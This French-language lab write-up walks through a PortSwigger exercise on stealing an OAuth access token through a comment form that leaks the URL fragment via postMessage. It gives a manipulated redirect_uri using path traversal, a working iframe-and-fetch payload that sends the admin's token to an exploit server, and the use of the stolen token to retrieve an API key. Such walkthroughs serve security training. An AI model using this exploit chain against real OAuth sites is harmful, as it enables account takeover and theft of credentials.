---
icon: key
---

# Vol de jeton d’accès OAuth via une page proxy

### Stealing OAuth access tokens via a proxy page

{% embed url="https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page" %}

**Objectif du laboratoire**

Ce laboratoire met en œuvre un service OAuth permettant l’authentification via un réseau social.\
Une validation insuffisante côté fournisseur OAuth permet de **rediriger le jeton d’accès vers une page arbitraire de l’application cliente**.

L’objectif est :

* d’identifier **une vulnérabilité secondaire** dans l’application cliente,
* de l’utiliser comme **page proxy** pour exfiltrer le jeton d’accès OAuth de l’administrateur,
* puis d’utiliser ce jeton pour récupérer **l’API key de l’admin**.

> L’administrateur ouvrira tout contenu envoyé depuis le serveur d’exploitation et dispose déjà d’une session OAuth active.

<figure><img src="../../.gitbook/assets/{B8CCF97D-A27D-40B7-B687-85D1F289C7FB}.png" alt=""><figcaption></figcaption></figure>

**Analyse de l’application cliente**

On observe une **zone de commentaires** sous les articles du blog.

Lors du chargement du formulaire de commentaire, une requête GET est envoyée vers

```http
GET /post/comment/comment-form
```

<figure><img src="../../.gitbook/assets/{46A50EAB-5BE1-43E5-ACED-1477BC0A8E01}.png" alt=""><figcaption></figcaption></figure>

Le formulaire est chargé dans une **iframe**, ce qui est visible dans le code source de la page du post :

{% code overflow="wrap" %}
```javascript
<iframe onload='this.height = this.contentWindow.document.body.scrollHeight + "px"' width=100% frameBorder=0 src='/post/comment/comment-form#postId=2'></iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{5044D36A-98B8-4625-AD8D-8CCF69920803}.png" alt=""><figcaption></figcaption></figure>

**Comportement JavaScript intéressant**

Le formulaire embarque un script JavaScript révélateur :

```javascript
<script>
    parent.postMessage({type: 'onload', data: window.location.href}, '*')
    function submitForm(form, ev) {
        ev.preventDefault();
        const formData = new FormData(document.getElementById("comment-form"));
        const hashParams = new URLSearchParams(window.location.hash.substr(1));
        const o = {};
        formData.forEach((v, k) => o[k] = v);
        hashParams.forEach((v, k) => o[k] = v);
        parent.postMessage({type: 'oncomment', content: o}, '*');
        form.reset();
    }
</script>
```

<figure><img src="../../.gitbook/assets/{277F316A-6093-4416-A3FE-284C4B4F0E3E}.png" alt=""><figcaption></figcaption></figure>

Points clés :

* Le script **lit le fragment URL (`#`)**.
* Il envoie son contenu à la page parente via `postMessage`.
* Cela permet de **faire remonter un jeton OAuth présent dans le fragment**.

Le formulaire de commentaire peut donc servir de **page proxy**.

**Exploitation via OAuth (flux implicite)**

On modifie la redirection OAuth pour pointer vers le formulaire de commentaire :

```bash
/../post/comment/comment-form
```

Exemple de requête OAuth manipulée :

```bash
GET /auth?client_id=bovgn6pnqo8u6y8pbvfsg&redirect_uri=https://0af800750488e51e80e41cce000900fd.web-security-academy.net/oauth-callback../post/comment/comment-form&response_type=token&nonce=-1640208972&scope=openid%20profile%20email 
```

Après authentification, le serveur OAuth redirige vers :

* /post/comment/comment-form#access\_token=ykNiftpsUeqLcCU-YsLcTQV40mETdrpdDeEIn8TpxFU

Le **jeton est donc exposé dans le fragment URL**, puis transmis au parent via `postMessage`.

<figure><img src="../../.gitbook/assets/{451D0316-C55E-4EE9-9BA2-A55D94E2A028}.png" alt=""><figcaption></figcaption></figure>

**Payload envoyé à la victime**

Depuis le serveur d’exploitation, on envoie le contenu suivant :

```javascript
<iframe src="https://oauth-0a65002f03f8a82f809a152b022a0086.oauth-server.net/auth?client_id=ie5f3rgr0m9qqnl0phsts&redirect_uri=https://0a8100e3034ba84780b9171a008800f5.web-security-academy.net/oauth-callback/../post/comment/comment-form&response_type=token&nonce=-191514846&scope=openid%20profile%20email">
</iframe>

<script>
window.addEventListener('message', function(e) {
  fetch("/" + encodeURIComponent(e.data.data));
})
</script>

```

Fonctionnement :

* L’iframe déclenche le flux OAuth implicite.
* Le jeton est injecté dans le fragment URL.
* Le formulaire de commentaire l’envoie via `postMessage`.
* Le script le capture et l’exfiltre vers le serveur d’exploitation.

**Récupération du jeton**

Dans les logs du serveur d’exploitation, on observe :

{% code overflow="wrap" %}
```bash
10.0.3.168      2026-01-02 20:09:43 +0000 "GET /https%3A%2F%2F0a8100e3034ba84780b9171a008800f5.web-security-academy.net%2Fpost%2Fcomment%2Fcomment-form%23access_token%3D0PVBpvJwVQWGtaF7uKFUxCNLayxgK5pbFrUPdEwZ5Qn%26expires_in%3D3600%26token_type%3DBearer%26scope%3Dopenid%2520profile%2520email HTTP/1.1" 404 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{C16C0546-3E15-426D-9EE0-B65DFFDA5448}.png" alt=""><figcaption></figcaption></figure>

Après décodage URL, le jeton est :

* 0PVBpvJwVQWGtaF7uKFUxCNLayxgK5pbFrUPdEwZ5Qn

<figure><img src="../../.gitbook/assets/{B2442F71-5C65-4ADA-9B16-D0D916221B8F}.png" alt=""><figcaption></figcaption></figure>

**Accès à l’API avec le jeton volé**

On utilise le jeton pour appeler l’endpoint `/me` du fournisseur OAuth

```http
GET /me HTTP/2
Host: oauth-0a65002f03f8a82f809a152b022a0086.oauth-server.net
Authorization: Bearer 0PVBpvJwVQWGtaF7uKFUxCNLayxgK5pbFrUPdEwZ5Qn
Content-Type: application/json
```

Réponse

{% code overflow="wrap" expandable="true" %}
```json
{
        "sub":"administrator",
        "apikey":"yQ9EksfkSsCZbuivwJ4VLCnR9rrRmH5r",
        "name":"Administrator",
        "email":"administrator@normal-user.net",
        "email_verified":true
}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{FEEDA113-9351-41C5-94B3-E9C0687FA240}.png" alt=""><figcaption></figcaption></figure>

**Résultat**

* Le jeton OAuth de l’administrateur a été volé.
* L’API key administrateur a été récupérée.
* Le laboratoire est validé avec succès.
